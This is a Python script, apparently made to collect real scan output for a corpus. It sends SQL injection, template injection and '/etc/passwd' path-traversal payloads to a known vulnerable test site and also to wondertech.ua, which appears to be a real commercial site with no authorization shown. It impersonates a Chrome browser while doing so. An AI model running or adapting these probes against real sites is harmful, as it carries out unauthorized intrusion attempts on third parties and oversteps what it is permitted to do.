#!/usr/bin/env python3
"""Capture REAL responses for the vulnerability classes used in corpus v9.

Bounded: one request per probe, <=3 rps, 25 s timeout, no brute force.
Outputs a compact JSON so corpus examples can quote genuine tool output instead
of invented numbers.
"""
import json
import sys
import time

from curl_cffi import requests as creq

MARKERS = [
    "Incorrect syntax", "System.Data.SqlClient", "SqlException", "Unclosed quotation",
    "ORA-", "Warning: mysql", "You have an error in your SQL syntax",
    "Traceback (most recent call last)", "PHP Warning", "Microsoft OLE DB",
    "49", "root:x:", "Access is denied", "IndexOutOfRange",
]

PROBES = [
    ("aspnet-baseline", "http://testaspnet.vulnweb.com/ReadNews.aspx?id=1"),
    ("aspnet-sqli-quote", 'http://testaspnet.vulnweb.com/ReadNews.aspx?id=1%27'),
    ("aspnet-sqli-numeric", 'http://testaspnet.vulnweb.com/ReadNews.aspx?id=1%20AND%201=1'),
    ("aspnet-idor", "http://testaspnet.vulnweb.com/ReadNews.aspx?id=2"),
    ("aspnet-product", "http://testaspnet.vulnweb.com/Product.aspx?cat=1"),
    ("aspnet-home", "http://testaspnet.vulnweb.com/"),
    ("wt-sqli-quote",
     "https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=11%2F2011%27"),
    ("wt-sqli-and",
     "https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=11%2F2011%27%20AND%20%271%27%3D%271"),
    ("wt-ssti",
     "https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=%24%7B7*7%7D"),
    ("wt-lfi",
     "https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=../../../../etc/passwd"),
]


def main():
    out = {}
    for name, url in PROBES:
        try:
            r = creq.get(url, impersonate="chrome", timeout=25, allow_redirects=True)
            body = r.text or ""
        except Exception as exc:
            out[name] = {"url": url, "error": f"{type(exc).__name__}: {str(exc)[:120]}"}
            time.sleep(0.4)
            continue
        found = {m: body.count(m) for m in MARKERS if m in body}
        title = ""
        if "<title>" in body:
            title = body.split("<title>", 1)[1].split("</title>", 1)[0].strip()[:80]
        out[name] = {
            "url": url,
            "status": r.status_code,
            "bytes": len(body.encode("utf-8", "replace")),
            "title": title,
            "markers": found,
            "server": (r.headers.get("server") or "")[:40],
        }
        time.sleep(0.4)
    print(json.dumps(out, ensure_ascii=False, indent=1))
    with open("/root/evidence/class_probes.json", "w", encoding="utf-8") as f:
        json.dump(out, f, ensure_ascii=False, indent=1)


if __name__ == "__main__":
    sys.exit(main())
